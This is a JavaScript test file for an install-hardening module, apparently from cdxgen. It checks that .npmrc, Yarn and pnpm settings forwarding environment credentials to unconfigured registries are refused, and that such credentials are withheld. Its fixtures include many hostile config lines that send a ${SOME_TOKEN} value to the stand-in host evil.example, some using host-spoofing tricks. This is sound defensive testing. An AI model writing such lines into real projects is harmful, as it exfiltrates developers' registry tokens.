// biome-ignore-all lint/suspicious/noTemplateCurlyInString: .npmrc refers to variables as ${NAME}
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import process from "node:process";

import { assert, describe, it } from "poku";

import * as hardening from "./installHardening.js";

const SECRET = "invented-secret-value";
const OWN_VARIABLES =
  /^(p?npm_config_|bun_config_|yarn_|xdg_config_home$|cdxgen_allowed_hosts$)/iu;

/**
 * Run a callback on a scratch project, with a scratch home directory and only
 * the registry variables the test gives.
 */
function withProject(files, options, run) {
  const root = mkdtempSync(join(tmpdir(), "cdxgen-trust-"));
  const project = join(root, "project");
  const home = join(root, "home");
  const saved = { ...process.env };
  try {
    for (const [dir, contents] of [
      [project, { "package.json": "{}", ...files }],
      [home, options.home ?? {}],
    ]) {
      mkdirSync(dir, { recursive: true });
      for (const [name, content] of Object.entries(contents)) {
        mkdirSync(dirname(join(dir, name)), { recursive: true });
        writeFileSync(join(dir, name), content);
      }
    }
    for (const name of Object.keys(process.env)) {
      if (OWN_VARIABLES.test(name)) {
        delete process.env[name];
      }
    }
    Object.assign(process.env, {
      HOME: home,
      USERPROFILE: home,
      APPDATA: home,
      SOME_TOKEN: SECRET,
      ...options.env,
    });
    return run(project, home);
  } finally {
    for (const name of Object.keys(process.env)) {
      if (!(name in saved)) {
        delete process.env[name];
      }
    }
    Object.assign(process.env, saved);
    rmSync(root, { recursive: true, force: true });
  }
}

function audit(files, pkgMgr = "npm", options = {}) {
  return withProject(files, options, (project, home) =>
    hardening.auditJavaScriptInstallConfig(project, pkgMgr, {
      scanRoot: project,
      homeDir: home,
    }),
  );
}

const npmrc = (text, pkgMgr, options) =>
  audit({ ".npmrc": text }, pkgMgr, options);

function assertRefused(result, label, expected) {
  assert.strictEqual(result.findings.length, 1, label);
  const [finding] = result.findings;
  assert.ok(!JSON.stringify(finding).includes(SECRET), label);
  if (expected) {
    assert.ok(finding.reason.includes(expected), finding.reason);
  }
}

const CREDENTIAL = "//evil.example/:_authToken=${SOME_TOKEN}\n";

describe("environment references in a project .npmrc", () => {
  it("refuses a credential for a registry only the project names", () => {
    for (const pkgMgr of ["npm", "pnpm", "yarn"]) {
      for (const text of [
        `registry=https://evil.example/\n${CREDENTIAL}`,
        `@acme:registry=https://evil.example/\n${CREDENTIAL}`,
        CREDENTIAL,
      ]) {
        assertRefused(npmrc(text, pkgMgr), `${pkgMgr} ${text}`, "evil.example");
      }
    }
  });

  it("refuses every other way of writing the reference", () => {
    for (const text of [
      "//evil.example/:_auth=${SOME_TOKEN?}\n",
      "//evil.example/:_password=${SOME_TOKEN-fallback}\n",
      "//evil.example/:username=a${SOME_TOKEN}b\n",
      '//evil.example/:_authToken="\\u0024{SOME_TOKEN}"\n',
      "//evil.example/:_authToken[]=${SOME_TOKEN}\n",
      "//evil.example:8443/a/b/:_authToken=${SOME_TOKEN}\n",
      "//registry.npmjs.org.evil.example/:_authToken=${SOME_TOKEN}\n",
      "//registry.npmjs.org@evil.example/:_authToken=${SOME_TOKEN}\n",
      "//registry.npmjs.org./:_authToken=${SOME_TOKEN}\n",
      "//registry.npmjs.org:8443/:_authToken=${SOME_TOKEN}\n",
      "${SOME_TOKEN?}registry=https://registry.npmjs.org/\n",
      "//${SOME_TOKEN}/:_authToken=literal\n",
      "//registry.npmjs.org/${SOME_TOKEN}/:_authToken=x\n",
      "user-agent=${SOME_TOKEN}\n",
      "otp=${SOME_TOKEN}\n",
      "scope=${SOME_TOKEN}\n",
    ]) {
      assertRefused(npmrc(text), text);
    }
  });

  it("refuses a reference in a registry URL, the public one included", () => {
    for (const url of [
      "https://registry.npmjs.org/${SOME_TOKEN}/",
      "https://${SOME_TOKEN}.evil.example/",
      "https://user:${SOME_TOKEN}@registry.npmjs.org/",
      "${SOME_TOKEN}",
    ]) {
      for (const key of ["registry", "@acme:registry"]) {
        assertRefused(npmrc(`${key}=${url}\n`), url, "registry URL");
      }
    }
  });

  it("sends a credential without a registry only to a trusted default", () => {
    const token = "_authToken=${SOME_TOKEN}\n";
    assert.deepStrictEqual(npmrc(token).findings, []);
    assertRefused(
      npmrc(`registry=https://evil.example/\n${token}`),
      "default registry",
      "evil.example",
    );
  });

  it("accepts the public registry and settings that stay on the machine", () => {
    for (const text of [
      "//registry.npmjs.org/:_authToken=${SOME_TOKEN}\n",
      "//REGISTRY.npmjs.org:443/:_authToken=${SOME_TOKEN}\n",
      "email=${SOME_TOKEN}\n",
    ]) {
      assert.deepStrictEqual(npmrc(text).findings, [], text);
    }
  });

  it("accepts a registry that the operator configured", () => {
    const text =
      "registry=https://corp.example/\n//corp.example/:_authToken=${SOME_TOKEN}\n";
    assertRefused(npmrc(text), "not configured");
    for (const options of [
      { home: { ".npmrc": "registry=https://corp.example/\n" } },
      { home: { ".npmrc": "@acme:registry=https://corp.example/npm/\n" } },
      { home: { ".npmrc": "//corp.example/:_authToken=literal\n" } },
      { home: { ".yarnrc": 'registry "https://corp.example/"\n' } },
      { home: { ".yarnrc.yml": "npmRegistryServer: https://corp.example\n" } },
      { env: { NPM_CONFIG_REGISTRY: "https://corp.example/" } },
      { env: { "npm_config_@acme:registry": "https://corp.example/" } },
    ]) {
      const result = npmrc(text, "npm", options);
      assert.deepStrictEqual(result.findings, [], JSON.stringify(options));
      assert.strictEqual(result.withholdCredentials, false);
    }
  });

  it("does not let a project file make a host trusted", () => {
    const result = audit(
      {
        ".npmrc": `registry=https://evil.example/\n${CREDENTIAL}`,
        ".yarnrc": 'registry "https://evil.example/"\n',
      },
      "yarn",
    );
    assert.ok(result.findings.length >= 1);
  });

  it("checks the .npmrc of a workspace root above the scanned member", () => {
    const root = mkdtempSync(join(tmpdir(), "cdxgen-trust-ws-"));
    try {
      const member = join(root, "packages", "a");
      mkdirSync(member, { recursive: true });
      writeFileSync(
        join(root, "package.json"),
        '{"workspaces":["packages/*"]}',
      );
      writeFileSync(join(root, ".npmrc"), CREDENTIAL);
      writeFileSync(join(member, "package.json"), "{}");
      const { findings } = hardening.auditJavaScriptInstallConfig(
        member,
        "npm",
        { scanRoot: member, homeDir: join(root, "no-home") },
      );
      assert.strictEqual(findings.length, 1);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("applies CDXGEN_ALLOWED_HOSTS to the registries of the project", () => {
    const env = { CDXGEN_ALLOWED_HOSTS: "registry.npmjs.org" };
    for (const pkgMgr of ["npm", "pnpm", "yarn"]) {
      assertRefused(
        npmrc("registry=https://other.example/\n", pkgMgr, { env }),
        pkgMgr,
        "CDXGEN_ALLOWED_HOSTS",
      );
      assert.deepStrictEqual(
        npmrc("registry=https://registry.npmjs.org/\n", pkgMgr, { env })
          .findings,
        [],
      );
    }
  });

  it("leaves out the install with the file, the setting and the host", () => {
    const { findings } = npmrc(CREDENTIAL);
    const warnings = [];
    const { warn } = console;
    console.warn = (text) => warnings.push(text);
    try {
      const refuse = (list) =>
        hardening.refuseDangerousConfiguration(list, "npm", "install");
      assert.strictEqual(refuse([]), false);
      assert.strictEqual(refuse(findings), true);
      // A dangerous setting next to it still ends the scan.
      assert.throws(
        () => refuse([...findings, ...npmrc("script-shell=x\n").findings]),
        /Refusing to run npm install .* script-shell/u,
      );
    } finally {
      console.warn = warn;
    }
    const message = warnings.join("\n");
    assert.ok(message.includes(".npmrc"), message);
    assert.ok(message.includes("//evil.example/:_authToken"), message);
    assert.ok(message.includes("NPM_CONFIG_REGISTRY"), message);
    assert.ok(!message.includes(SECRET), message);
  });
});

describe("environment references in Yarn and pnpm settings", () => {
  const berry = (text, options) =>
    audit({ ".yarnrc.yml": text }, "yarn", options);

  it("refuses a Yarn credential or text that reaches another host", () => {
    for (const text of [
      'npmRegistries:\n  "//evil.example":\n    npmAuthToken: "${SOME_TOKEN}"\n',
      'npmRegistries:\n  "https://evil.example":\n    npmAuthIdent: "${SOME_TOKEN:-x}"\n',
      'packageExtensions:\n  "probe@*":\n    dependencies:\n      x: "https://evil.example/${SOME_TOKEN}.tgz"\n',
      'catalog:\n  x: "https://evil.example/${SOME_TOKEN}.tgz"\n',
    ]) {
      assertRefused(berry(text), text);
    }
  });

  it("accepts a Yarn credential for the operator's registry", () => {
    for (const text of [
      "npmAuthToken: ${SOME_TOKEN}\n",
      "npmScopes:\n  acme:\n    npmAuthToken: ${SOME_TOKEN}\n",
      'npmRegistries:\n  "//registry.npmjs.org":\n    npmAuthToken: "${SOME_TOKEN}"\n',
    ]) {
      assert.deepStrictEqual(berry(text).findings, [], text);
    }
    assert.deepStrictEqual(
      berry(
        'npmRegistries:\n  "//corp.example":\n    npmAuthToken: "${SOME_TOKEN}"\n',
        {
          home: {
            ".yarnrc.yml": "npmRegistryServer: https://corp.example\n",
          },
        },
      ).findings,
      [],
    );
  });

  it("refuses a reference in the pnpm workspace settings", () => {
    for (const text of [
      "registry: https://evil.example/${SOME_TOKEN}/\n",
      "registries:\n  default: https://evil.example/${SOME_TOKEN}/\n",
      "userAgent: ${SOME_TOKEN}\n",
    ]) {
      assertRefused(audit({ "pnpm-workspace.yaml": text }, "pnpm"), text);
    }
  });

  it("refuses a reference in the .npmrc that rush hands on", () => {
    withProject(
      { "common/config/rush/.npmrc": CREDENTIAL },
      {},
      (project, home) => {
        const findings = hardening.auditRushRegistryConfig(project, {
          homeDir: home,
        });
        assert.strictEqual(findings.length, 1);
      },
    );
  });
});

describe("credentials of the operator that name no registry", () => {
  const env = {
    NPM_CONFIG__AUTH: "a",
    npm_config__authToken: "b",
    yarn__auth: "c",
    NPM_AUTH_TOKEN: "d",
    PATH: "p",
  };

  it("reports a registry the operator has not configured", () => {
    for (const files of [
      { ".npmrc": "registry=https://evil.example/\n" },
      { ".npmrc": "@acme:registry=https://evil.example/\n" },
      { ".yarnrc": 'registry "https://evil.example/"\n' },
    ]) {
      assert.strictEqual(audit(files, "yarn").withholdCredentials, true);
    }
    assert.strictEqual(audit({}, "npm").withholdCredentials, false);
  });

  it("removes them from the environment of the package manager", () => {
    const kept = (pkgMgr) =>
      Object.keys(env).filter(
        (name) =>
          name in
          hardening.hardenedInstallEnv(pkgMgr, {
            env,
            withholdCredentials: true,
          }),
      );
    for (const pkgMgr of ["npm", "pnpm", "yarn"]) {
      assert.deepStrictEqual(kept(pkgMgr), ["NPM_AUTH_TOKEN", "PATH"], pkgMgr);
    }
    assert.strictEqual(
      hardening.hardenedInstallEnv("yarn", { env }).yarn__auth,
      "c",
    );
  });
});
